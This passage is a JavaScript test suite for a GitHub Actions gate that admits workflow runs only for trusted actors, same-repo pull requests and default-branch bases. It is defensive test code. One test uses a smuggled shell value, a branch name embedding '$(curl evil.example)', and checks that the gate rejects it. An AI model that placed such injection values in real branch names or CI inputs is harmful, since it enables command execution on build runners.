import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { afterEach, beforeEach, test } from "node:test";
import { fileURLToPath } from "node:url";

import { readOutputs } from "../check-kill-switch/fixtures/read-outputs.mjs";
import { createRateLimitLatch, RateLimitStop } from "../log-api-budget/rate-guard.mjs";
import { commitPulls as readCommitPulls, createGitHub, GitHubError, readStore } from "../../scripts/lib/github-client.mjs";
import { appCloseKind, isTrustedClose } from "./close-trust.mjs";
import { loadTrustedActors, main, readDefaultBranchTip, requireBehindTip } from "./check-trusted-trigger.mjs";
import { tempDir } from "../../../lib/test-tmp.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const FIXTURES = path.join(HERE, "fixtures");
const SCRIPT = path.join(HERE, "check-trusted-trigger.mjs");
const REPOSITORY = "melodic-software/claude-code-plugins";
const LIST = path.join(FIXTURES, "trusted-actors.json");
const HEAD_SHA = "1111111111111111111111111111111111111111";
const BASE_SHA = "2222222222222222222222222222222222222222";
const STRANGER = { login: "stranger", id: 9999001, type: "User" };
const OWN_RUN_ID = "39000000001";
const OWN_ROUTE = `GET /repos/${REPOSITORY}/actions/runs/${OWN_RUN_ID}`;
const USERS = {
  "kyle-sexton": { login: "kyle-sexton", id: 153232337, type: "User" },
  stranger: STRANGER,
  "claude[bot]": { login: "claude[bot]", id: 209825114, type: "Bot" },
  "melodic-automation-lanes[bot]": { login: "melodic-automation-lanes[bot]", id: 337595936, type: "Bot" },
  "github-actions[bot]": { login: "github-actions[bot]", id: 41898282, type: "Bot" },
  "github-merge-queue[bot]": { login: "github-merge-queue[bot]", id: 118344674, type: "Bot" },
};
const IMPOSTOR = { login: "kyle-sexton", id: 9999002, type: "User" };

const fixture = (name) => JSON.parse(readFileSync(path.join(FIXTURES, name), "utf8"));

const HEAD_REF_ROUTE = `GET /repos/${REPOSITORY}/git/ref/heads/feat/lane-probe`;
const HEAD_REF_AT = { ref: "refs/heads/feat/lane-probe", object: { sha: HEAD_SHA, type: "commit" } };

function fakeGitHub(routes) {
  const calls = [];
  const github = async (method, apiPath) => {
    calls.push(`${method} ${apiPath}`);
    const key = `${method} ${apiPath}`;
    if (key === HEAD_REF_ROUTE && !(key in routes)) {
      return structuredClone(HEAD_REF_AT);
    }
    if (!(key in routes)) {
      throw new GitHubError(404, key);
    }
    const value = typeof routes[key] === "function" ? routes[key]() : routes[key];
    if (value instanceof GitHubError) {
      throw value;
    }
    return structuredClone(value);
  };
  github.calls = calls;
  github.routes = routes;
  return github;
}

function inTurn(...values) {
  let read = 0;
  return () => values[Math.min(read++, values.length - 1)];
}

function fakeSleep() {
  const waits = [];
  const sleep = async (ms) => {
    waits.push(ms);
  };
  sleep.waits = waits;
  return sleep;
}

let dir;
beforeEach(() => {
  dir = tempDir("trusted-trigger-");
});
afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
});

function writeJson(name, value) {
  const file = path.join(dir, name);
  writeFileSync(file, typeof value === "string" ? value : JSON.stringify(value));
  return file;
}

function optionalEnv(entries) {
  return Object.fromEntries(Object.entries(entries).filter(([, value]) => value !== undefined));
}

async function gate({
  eventName,
  event,
  github = fakeGitHub({}),
  list = LIST,
  prNumber = "",
  deniedActorIds = "",
  triggeringActor = "kyle-sexton",
  lanesAppId,
  requirePr,
  runId = OWN_RUN_ID,
  requireKind,
  appLabel,
  appFieldId,
  appFieldOption,
  appFieldName,
  appFieldOptionName,
  appFieldConfig,
  runAttempt = "1",
  rerunner = USERS[triggeringActor.toLowerCase()],
  ownRun,
  sleep = fakeSleep(),
  attemptTimeoutMs,
  faultReason,
  botSenderIds,
  issueAuthor,
}) {
  const outputPath = writeJson("output", "");
  const ownRoute = `GET /repos/${REPOSITORY}/actions/runs/${runId}`;
  const record = ownRun !== undefined ? ownRun : { id: Number(runId), run_attempt: Number(runAttempt), triggering_actor: rerunner };
  const withOwnRun = async (method, apiPath, ...rest) => {
    const key = `${method} ${apiPath}`;
    if (key !== ownRoute || key in (github.routes ?? {})) {
      return github(method, apiPath, ...rest);
    }
    github.calls?.push(key);
    if (record instanceof GitHubError) {
      throw record;
    }
    return structuredClone(record);
  };
  await main({
    env: {
      EVENT_NAME: eventName,
      EVENT_PATH: writeJson("event.json", event),
      TRUSTED_ACTORS_PATH: list,
      PR_NUMBER: prNumber,
      DENIED_ACTOR_IDS: deniedActorIds,
      REPOSITORY,
      GITHUB_OUTPUT: outputPath,
      ...optionalEnv({
        LANES_APP_ID: lanesAppId,
        REQUIRE_PR: requirePr,
        GITHUB_RUN_ID: runId,
        REQUIRE_KIND: requireKind,
        APP_LABEL: appLabel,
        APP_FIELD_ID: appFieldId,
        APP_FIELD_OPTION: appFieldOption,
        APP_FIELD_NAME: appFieldName,
        APP_FIELD_OPTION_NAME: appFieldOptionName,
        APP_FIELD_CONFIG: appFieldConfig,
        GITHUB_RUN_ATTEMPT: runAttempt,
        FAULT_REASON: faultReason,
        BOT_SENDER_IDS: botSenderIds,
        ISSUE_AUTHOR: issueAuthor,
      }),
    },
    github: withOwnRun,
    sleep,
    attemptTimeoutMs,
  });
  return readOutputs(readFileSync(outputPath, "utf8"));
}

const STOPPED = (reason) => ({
  proceed: "false",
  reason,
  "pr-number": "",
  "head-ref": "",
  "head-sha": "",
  "base-sha": "",
  "pr-base-sha": "",
});
const PROCEED = {
  proceed: "true",
  reason: "ok",
  "pr-number": "42",
  "head-ref": "feat/lane-probe",
  "head-sha": HEAD_SHA,
  "base-sha": BASE_SHA,
  "pr-base-sha": BASE_SHA,
};

test("pull_request: same-repo PR from a listed author and actor proceeds", async () => {
  assert.deepEqual(
    await gate({ eventName: "pull_request", event: fixture("event-pull-request.json") }),
    PROCEED,
  );
});

test("pull_request: a fork PR stops with fork", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.repo.full_name = "stranger/claude-code-plugins";
  event.pull_request.head.repo.fork = true;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("fork"));
});

test("pull_request: a null head repo counts as a fork", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.repo = null;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("fork"));
});

test("pull_request: an unlisted actor stops with untrusted-actor", async () => {
  const event = fixture("event-pull-request.json");
  event.sender = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-actor"));
});

test("pull_request: an unlisted PR author stops with untrusted-author", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.user = STRANGER;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-author"));
});

test("pull_request: a listed login under a different id is not trusted", async () => {
  const event = fixture("event-pull-request.json");
  event.sender = { login: "kyle-sexton", id: 123, type: "User" };
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-actor"));
});

test("pull_request: a head ref with shell syntax stops with no-pr", async () => {
  const event = fixture("event-pull-request.json");
  event.pull_request.head.ref = "feat/$(curl evil.example)";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("no-pr"));
});

test("pull_request: a renamed login keeps trust through its listed id", async () => {
  const event = fixture("event-pull-request.json");
  event.sender.login = "kyle-renamed";
  event.pull_request.user.login = "kyle-renamed";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("workflow_dispatch: resolves the head ref of a same-repo PR by fetching it", async () => {
  const github = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/42`]: fixture("api-pull-42.json"),
  });
  const outputs = await gate({
    eventName: "workflow_dispatch",
    event: fixture("event-workflow-dispatch.json"),
    github,
    prNumber: "42",
  });
  assert.deepEqual(outputs, PROCEED);
  assert.deepEqual(github.calls, [`GET /repos/${REPOSITORY}/pulls/42`, HEAD_REF_ROUTE, OWN_ROUTE]);
});

test("workflow_dispatch: a fetched PR with a null head repo counts as a fork", async () => {
  const pull = fixture("api-pull-42.json");
  pull.head.repo = null;
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: pull });
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42",
    }),
    STOPPED("fork"),
  );
});

test("workflow_dispatch: a fork PR stops with fork without reading its branch or waiting", async () => {
  const pull = fixture("api-pull-42.json");
  pull.head.repo = { id: 2, full_name: "stranger/claude-code-plugins", fork: true };
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: pull });
  const sleep = fakeSleep();
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42",
      sleep,
    }),
    STOPPED("fork"),
  );
  assert.deepEqual(github.calls, [`GET /repos/${REPOSITORY}/pulls/42`]);
  assert.deepEqual(sleep.waits, []);
});

test("workflow_dispatch: no PR number stops with no-pr", async () => {
  assert.deepEqual(
    await gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json") }),
    STOPPED("no-pr"),
  );
});

test("workflow_dispatch: a PR number that is not a positive integer stops before any request", async () => {
  const github = fakeGitHub({});
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      github,
      prNumber: "42/../../user",
    }),
    STOPPED("no-pr"),
  );
  assert.deepEqual(github.calls, []);
});

test("workflow_dispatch: a PR that cannot be fetched stops with no-pr", async () => {
  assert.deepEqual(
    await gate({
      eventName: "workflow_dispatch",
      event: fixture("event-workflow-dispatch.json"),
      prNumber: "42",
    }),
    STOPPED("no-pr"),
  );
});

test("workflow_dispatch: an unlisted dispatcher stops with untrusted-actor", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.sender = STRANGER;
  const github = fakeGitHub({
    [`GET /repos/${REPOSITORY}/pulls/42`]: fixture("api-pull-42.json"),
  });
  assert.deepEqual(
    await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }),
    STOPPED("untrusted-actor"),
  );
});

const commitPulls = `GET /repos/${REPOSITORY}/commits/${HEAD_SHA}/pulls?per_page=100&page=1`;

test("workflow_run: empty pull_requests still resolves a same-repo PR by fetching", async () => {
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    PROCEED,
  );
});

const GRAPHQL_PULL_42 = {
  number: 42,
  state: "OPEN",
  isDraft: false,
  headRefName: "feat/lane-probe",
  headRefOid: HEAD_SHA,
  baseRefName: "main",
  baseRefOid: "2222222222222222222222222222222222222222",
  headRepository: { nameWithOwner: REPOSITORY },
  author: { __typename: "User", login: "kyle-sexton", databaseId: 153232337 },
  labels: { nodes: [], pageInfo: { hasNextPage: false } },
};
const associated = (...nodes) => ({
  data: { repository: { object: { associatedPullRequests: { nodes, pageInfo: { hasNextPage: false } } } } },
});

test("workflow_run: a commit pulls read that fails falls back to the commit's GraphQL pull requests", async () => {
  const github = fakeGitHub({
    [commitPulls]: new GitHubError(500, commitPulls),
    "POST /graphql": associated(GRAPHQL_PULL_42, { ...GRAPHQL_PULL_42, number: 7, state: "MERGED" }),
  });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    PROCEED,
  );
  assert.deepEqual(github.calls.slice(0, 2), [commitPulls, "POST /graphql"]);
});

test("workflow_run: a GraphQL fallback with no open pull request stops with no-pr", async () => {
  const github = fakeGitHub({
    [commitPulls]: new GitHubError(500, commitPulls),
    "POST /graphql": associated({ ...GRAPHQL_PULL_42, state: "CLOSED" }),
  });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

const TIMEOUT_5S = { timeout: 5000 };
test("workflow_run: a hung GraphQL fallback is aborted at the attempt timeout and stops with no-pr", TIMEOUT_5S, async () => {
  const base = fakeGitHub({ [commitPulls]: new GitHubError(500, commitPulls) });
  const github = async (method, apiPath, body, headers, options) => {
    if (method !== "POST" || apiPath !== "/graphql") {
      return base(method, apiPath, body, headers);
    }
    base.calls.push(`${method} ${apiPath}`);
    return new Promise((_, reject) => options?.signal?.addEventListener("abort", () => reject(options.signal.reason)));
  };
  github.calls = base.calls;
  github.routes = base.routes;
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github, attemptTimeoutMs: 5 }),
    STOPPED("no-pr"),
  );
  assert.deepEqual(base.calls.slice(0, 2), [commitPulls, "POST /graphql"]);
});

test("workflow_run: a fork head_repository stops with fork before any request", async () => {
  const event = fixture("event-workflow-run.json");
  event.workflow_run.head_repository.full_name = "stranger/claude-code-plugins";
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("fork"));
  assert.deepEqual(github.calls, []);
});

test("workflow_run: a run with no associated open PR stops with no-pr", async () => {
  const github = fakeGitHub({ [commitPulls]: [] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: a PR whose head moved past the run's SHA stops with no-pr", async () => {
  const moved = fixture("api-pull-42.json");
  moved.head.sha = "3333333333333333333333333333333333333333";
  const github = fakeGitHub({ [commitPulls]: [moved] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: two open same-repo PRs on the SHA are ambiguous and stop with no-pr", async () => {
  const second = fixture("api-pull-42.json");
  second.number = 43;
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json"), second] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event: fixture("event-workflow-run.json"), github }),
    STOPPED("no-pr"),
  );
});

test("workflow_run: an unlisted actor of the failed run stops with untrusted-actor", async () => {
  const event = fixture("event-workflow-run.json");
  event.workflow_run.triggering_actor = STRANGER;
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(
    await gate({ eventName: "workflow_run", event, github }),
    STOPPED("untrusted-actor"),
  );
});

test("pull_request: a PR stacked on a non-default branch stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  event.pull_request.base.ref = "feat/stack-parent";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("pull_request: a PR into a default branch not named main proceeds", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "trunk";
  event.pull_request.base.ref = "trunk";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("pull_request: a payload with no default branch stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  delete event.repository.default_branch;
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("workflow_dispatch: a fetched PR on a non-default base stops with untrusted-base", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.repository.default_branch = "main";
  const pull = fixture("api-pull-42.json");
  pull.base.ref = "feat/stack-parent";
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: pull });
  assert.deepEqual(
    await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }),
    STOPPED("untrusted-base"),
  );
});

test("workflow_run: a PR on a non-default base stops with untrusted-base", async () => {
  const event = fixture("event-workflow-run.json");
  event.repository.default_branch = "main";
  const pull = fixture("api-pull-42.json");
  pull.base.ref = "feat/stack-parent";
  const github = fakeGitHub({ [commitPulls]: [pull] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("untrusted-base"));
});

const STACK_BASE_SHA = "3333333333333333333333333333333333333333";
const asLayer = (pull, stackBase = "main") => {
  pull.base.ref = "feat/stack-parent";
  pull.stack = { id: 1, number: 7, position: 2, size: 2, base: { ref: stackBase, sha: STACK_BASE_SHA } };
  return pull;
};
const LAYER_PROCEED = { ...PROCEED, "base-sha": STACK_BASE_SHA, "pr-base-sha": BASE_SHA };

test("pull_request: a stack layer whose stack targets the default branch proceeds on the stack base SHA", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  asLayer(event.pull_request);
  assert.deepEqual(await gate({ eventName: "pull_request", event }), LAYER_PROCEED);
});

test("pull_request: a stack layer whose stack targets another branch stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  asLayer(event.pull_request, "release/x");
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("pull_request: a stack layer whose stack base SHA is malformed stops with untrusted-base", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  asLayer(event.pull_request).stack.base.sha = "main";
  assert.deepEqual(await gate({ eventName: "pull_request", event }), STOPPED("untrusted-base"));
});

test("pull_request: a PR into the default branch keeps its own base SHA when it is a stack's bottom layer", async () => {
  const event = fixture("event-pull-request.json");
  event.repository.default_branch = "main";
  event.pull_request.base.ref = "main";
  event.pull_request.stack = { id: 1, number: 7, position: 1, size: 2, base: { ref: "main", sha: STACK_BASE_SHA } };
  assert.deepEqual(await gate({ eventName: "pull_request", event }), PROCEED);
});

test("workflow_dispatch: a fetched stack layer on the default branch proceeds on the stack base SHA", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: asLayer(fixture("api-pull-42.json")) });
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }), LAYER_PROCEED);
});

test("workflow_dispatch: a fetched stack layer on another branch stops with untrusted-base", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [`GET /repos/${REPOSITORY}/pulls/42`]: asLayer(fixture("api-pull-42.json"), "release/x") });
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }), STOPPED("untrusted-base"));
});

test("workflow_run: a stack layer on the default branch proceeds on the stack base SHA", async () => {
  const event = fixture("event-workflow-run.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [commitPulls]: [asLayer(fixture("api-pull-42.json"))] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), LAYER_PROCEED);
});

test("workflow_run: a stack layer on another branch stops with untrusted-base", async () => {
  const event = fixture("event-workflow-run.json");
  event.repository.default_branch = "main";
  const github = fakeGitHub({ [commitPulls]: [asLayer(fixture("api-pull-42.json"), "release/x")] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("untrusted-base"));
});

const pullRoute = `GET /repos/${REPOSITORY}/pulls/42`;
const TIP_SHA = "5555555555555555555555555555555555555555";
const tipRoute = `GET /repos/${REPOSITORY}/git/ref/heads/main`;
const tagRoute = `GET /repos/${REPOSITORY}/git/ref/tags/main`;
const ACTIONS_BOT = { login: "github-actions[bot]", id: 41898282, type: "Bot" };
const KYLE = { login: "kyle-sexton", id: 153232337, type: "User" };
const TIP_REF = { ref: "refs/heads/main", object: { sha: TIP_SHA, type: "commit" } };

test("workflow_dispatch: a github-actions[bot] sender is refused by the sender check", async () => {
  const event = fixture("event-workflow-dispatch.json");
  event.sender = ACTIONS_BOT;
  const github = fakeGitHub({ [pullRoute]: fixture("api-pull-42.json") });
  assert.deepEqual(await gate({ eventName: "workflow_dispatch", event, github, prNumber: "42" }), STOPPED("untrusted-actor"));
  assert.deepEqual(github.calls, [pullRoute, HEAD_REF_ROUTE]);
});

test("workflow_run: an upstream attempt 2 that github-actions[bot] started is refused by the actor check", async () => {
  const event = fixture("event-workflow-run.json");
  event.workflow_run.run_attempt = 2;
  event.workflow_run.triggering_actor = ACTIONS_BOT;
  const github = fakeGitHub({ [commitPulls]: [fixture("api-pull-42.json")] });
  assert.deepEqual(await gate({ eventName: "workflow_run", event, github }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.includes(OWN_ROUTE), "refused before the re-runner read");
});

test("default-branch tip: refused when a tag shares the branch name, the tip ref is wrong or unreadable, or the head is not behind it", async () => {
  const tip = (routes) => readDefaultBranchTip(fakeGitHub({ [tipRoute]: TIP_REF, ...routes }), REPOSITORY, "main", "off-main");
  assert.equal(await tip({}), TIP_SHA);
  for (const [label, routes, fault] of [
    ["a tag sharing the branch name", { [tagRoute]: { ref: "refs/tags/main", object: { sha: HEAD_SHA, type: "commit" } } }, false],
    ["a tag lookup answered 500", { [tagRoute]: new GitHubError(500, "tag") }, true],
    ["a tip ref naming another branch", { [tipRoute]: { ...TIP_REF, ref: "refs/heads/main-old" } }, false],
    ["a tip ref without a commit SHA", { [tipRoute]: { ...TIP_REF, object: { sha: "main" } } }, false],
    ["a failed tip ref read", { [tipRoute]: new GitHubError(404, "tip") }, false],
  ]) {
    await assert.rejects(tip(routes), { reason: "off-main", fault }, label);
  }
  const compare = `GET /repos/${REPOSITORY}/compare/${HEAD_SHA}...${TIP_SHA}`;
  for (const status of ["ahead", "identical"]) {
    await requireBehindTip(fakeGitHub({ [compare]: { status } }), REPOSITORY, HEAD_SHA, TIP_SHA, "off-main");
  }
  for (const status of ["diverged", "behind"]) {
    await assert.rejects(requireBehindTip(fakeGitHub({ [compare]: { status } }), REPOSITORY, HEAD_SHA, TIP_SHA, "off-main"), { reason: "off-main" }, status);
  }
});

const ACTORS_OK = { ...STOPPED("ok"), proceed: "true" };

function actorOnly({ eventName = "workflow_dispatch", event, ...rest }) {
  const github = fakeGitHub({});
  return gate({
    eventName,
    event: event ?? { sender: KYLE, repository: { full_name: REPOSITORY } },
    github,
    requirePr: "false",
    ...rest,
  }).then((outputs) => ({ outputs, calls: github.calls }));
}

test("actor-only: a listed sender and triggering actor on workflow_dispatch proceed without a PR", async () => {
  assert.deepEqual(await actorOnly({}), { outputs: ACTORS_OK, calls: [OWN_ROUTE] });
});

test("actor-only: an unlisted workflow_dispatch sender stops with untrusted-actor", async () => {
  const { outputs } = await actorOnly({ event: { sender: STRANGER } });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("actor-only: a denied workflow_dispatch sender stops with bot-actor", async () => {
  const { outputs } = await actorOnly({ deniedActorIds: "153232337" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
});

test("actor-only: an unlisted triggering actor on workflow_dispatch stops", async () => {
  const { outputs } = await actorOnly({ triggeringActor: "stranger" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("actor-only: a push checks only the triggering actor", async () => {
  const { outputs, calls } = await actorOnly({
    eventName: "push",
    event: { sender: STRANGER },
    triggeringActor: "kyle-sexton",
  });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

test("actor-only: a push with an unlisted triggering actor stops", async () => {
  const { outputs } = await actorOnly({
    eventName: "push",
    event: { sender: KYLE },
    triggeringActor: "github-merge-queue[bot]",
  });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("actor-only: a push with a denied triggering actor stops", async () => {
  const { outputs } = await actorOnly({ eventName: "push", deniedActorIds: "153232337" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("actor-only: a pr-number is not read", async () => {
  const { outputs, calls } = await actorOnly({ prNumber: "42" });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

for (const eventName of ["pull_request", "workflow_run", "schedule"]) {
  test(`actor-only: a ${eventName} event stops with no-pr`, async () => {
    const { outputs } = await actorOnly({ eventName });
    assert.deepEqual(outputs, STOPPED("no-pr"));
  });
}

const intake = (rest) => actorOnly({ requireKind: "human", botSenderIds: "41898282,337595936", issueAuthor: "true", ...rest });
const opened = (sender, author = sender, action = "opened") => ({ action, sender, issue: { number: 7, user: author }, repository: { full_name: REPOSITORY } });

test("intake: an issue a listed human opened proceeds", async () => {
  assert.deepEqual((await intake({ eventName: "issues", event: opened(KYLE) })).outputs, ACTORS_OK);
});

test("intake: an issue the lanes App opened proceeds as a named bot sender", async () => {
  const app = { login: "melodic-automation-lanes[bot]", id: 337595936, type: "Bot" };
  assert.deepEqual((await intake({ eventName: "issues", event: opened(app), triggeringActor: app.login, rerunner: app })).outputs, ACTORS_OK);
});

test("intake: a dispatch from github-actions[bot] proceeds as a named bot sender, and only a listed human re-runs it", async () => {
  const event = { sender: ACTIONS_BOT, repository: { full_name: REPOSITORY } };
  const bot = { triggeringActor: "github-actions[bot]", rerunner: ACTIONS_BOT };
  assert.deepEqual((await intake({ event, ...bot })).outputs, ACTORS_OK);
  assert.deepEqual((await intake({ event, ...bot, runAttempt: "2" })).outputs, STOPPED("untrusted-rerunner"));
  assert.deepEqual((await intake({ event, runAttempt: "2" })).outputs, ACTORS_OK);
});

test("intake: a listed bot that is not a named bot sender stops", async () => {
  const dependabot = { login: "dependabot[bot]", id: 49699333, type: "Bot" };
  assert.deepEqual((await intake({ event: { sender: dependabot, repository: { full_name: REPOSITORY } } })).outputs, STOPPED("untrusted-actor"));
  assert.deepEqual((await intake({ eventName: "issues", event: opened(dependabot) })).outputs, STOPPED("untrusted-actor"));
});

test("intake: a user whose id matches a bot sender id is not admitted as that bot", async () => {
  const lookalike = { login: "lookalike", id: 41898282, type: "User" };
  assert.deepEqual((await intake({ event: { sender: lookalike, repository: { full_name: REPOSITORY } } })).outputs, STOPPED("untrusted-actor"));
});

test("intake: an issue opened by someone else, or reopened or edited, stops", async () => {
  assert.deepEqual((await intake({ eventName: "issues", event: opened(KYLE, STRANGER) })).outputs, STOPPED("untrusted-actor"));
  for (const action of ["reopened", "edited", "labeled"]) {
    assert.deepEqual((await intake({ eventName: "issues", event: opened(KYLE, KYLE, action) })).outputs, STOPPED("untrusted-actor"), action);
  }
});

test("intake: an issue an unlisted person opened stops", async () => {
  assert.deepEqual((await intake({ eventName: "issues", event: opened(STRANGER) })).outputs, STOPPED("untrusted-actor"));
});

test("intake: a malformed bot sender list stops with list-unreadable", async () => {
  assert.deepEqual((await intake({ botSenderIds: "41898282,abc" })).outputs, STOPPED("list-unreadable"));
});

test("actor-only: an issues label from a listed human proceeds without a PR", async () => {
  const { outputs, calls } = await actorOnly({ eventName: "issues", requireKind: "human" });
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

test("actor-only: an issues label from an unlisted sender stops with untrusted-actor", async () => {
  const { outputs } = await actorOnly({ eventName: "issues", event: { sender: STRANGER } });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("actor-only: an issues label from a denied sender stops with bot-actor", async () => {
  const { outputs } = await actorOnly({ eventName: "issues", deniedActorIds: "153232337" });
  assert.deepEqual(outputs, STOPPED("bot-actor"));
});

const LISTED_BOT = { login: "claude[bot]", id: 209825114, type: "Bot" };

test("require-kind: human refuses an issues label applied by a listed bot", async () => {
  const { outputs } = await actorOnly({ eventName: "issues", event: { sender: LISTED_BOT }, requireKind: "human" });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("require-kind: empty keeps a listed bot sender acceptable in actor-only mode", async () => {
  const { outputs } = await actorOnly({
    event: { sender: LISTED_BOT },
    triggeringActor: "claude[bot]",
    requireKind: "",
  });
  assert.deepEqual(outputs, ACTORS_OK);
});

test("require-kind: human accepts a listed human sender and triggering actor", async () => {
  const { outputs } = await actorOnly({ requireKind: "human" });
  assert.deepEqual(outputs, ACTORS_OK);
});

test("require-kind: human refuses a listed bot sender with untrusted-actor", async () => {
  const { outputs } = await actorOnly({ event: { sender: LISTED_BOT }, requireKind: "human" });
  assert.deepEqual(outputs, STOPPED("untrusted-actor"));
});

test("require-kind: human refuses a listed bot triggering actor with untrusted-rerunner", async () => {
  const { outputs } = await actorOnly({ triggeringActor: "claude[bot]", requireKind: "human" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("require-kind: human refuses a listed bot re-runner of a push", async () => {
  const { outputs } = await actorOnly({
    eventName: "push",
    triggeringActor: "claude[bot]",
    requireKind: "human",
  });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("require-kind: a value other than empty or human stops with no-pr", async () => {
  const { outputs } = await actorOnly({ requireKind: "bot" });
  assert.deepEqual(outputs, STOPPED("no-pr"));
});

const LANES_APP = { login: "melodic-automation-lanes[bot]", id: 337595936, type: "Bot" };

function appLabel({ label = "agent-ready", action = "labeled", sender = LANES_APP, eventName = "issues", ...rest } = {}) {
  const github = fakeGitHub({});
  return gate({
    eventName,
    event: { action, label: { name: label }, issue: { number: 7 }, sender, repository: { full_name: REPOSITORY } },
    github,
    requirePr: "false",
    requireKind: "human",
    deniedActorIds: "337595936",
    lanesAppId: "337595936",
    appLabel: "agent-ready",
    triggeringActor: "melodic-automation-lanes[bot]",
    ...rest,
  }).then((outputs) => ({ outputs, calls: github.calls }));
}

test("app-label: the App's agent-ready label proceeds on the label alone and reads only its own run", async () => {
  const { outputs, calls } = await appLabel();
  assert.deepEqual(outputs, ACTORS_OK);
  assert.deepEqual(calls, [OWN_ROUTE]);
});

test("app-label: a listed human re-running the App's run proceeds", async () => {
  const { outputs } = await appLabel({ triggeringActor: "kyle-sexton" });
  assert.deepEqual(outputs, ACTORS_OK);
});

test("app-label: a denied human re-running the App's run stops with untrusted-rerunner", async () => {
  const { outputs } = await appLabel({ deniedActorIds: "337595936 153232337", triggeringActor: "kyle-sexton" });
  assert.deepEqual(outputs, STOPPED("untrusted-rerunner"));
});

test("app-label: an event with no issue number stops with untrusted-actor", async () => {
